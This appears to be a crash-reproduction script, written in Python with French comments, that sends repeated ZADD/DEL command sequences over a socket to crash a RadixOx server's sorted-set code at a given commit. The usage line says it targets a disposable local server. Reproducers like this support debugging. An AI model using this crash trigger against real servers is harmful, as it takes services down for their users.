# SIGSEGV ZSet (base a664d33). Usage : zset_segv.py <port d'un serveur RadixOx jetable>
import socket, sys
e = lambda *a: b"*%d\r\n" % len(a) + b"".join(b"$%d\r\n%s\r\n" % (len(x), x) for x in a)
add = lambda n: e(b"ZADD", b"k", *[x for i in range(n) for x in (b"7", b"m%04d" % i)])
s = socket.create_connection(("127.0.0.1", int(sys.argv[1]))); s.settimeout(5); f = s.makefile("rb")
for i in range(500):
    s.sendall(add(500)); f.readline()
    s.sendall(e(b"DEL", b"k") + add(200) + e(b"ZADD", b"k", b"7", b"m%04dx" % i) + e(b"DEL", b"k"))
    if not all(f.readline() for _ in range(4)): sys.exit("serveur mort au tour %d" % i)
print("serveur vivant")
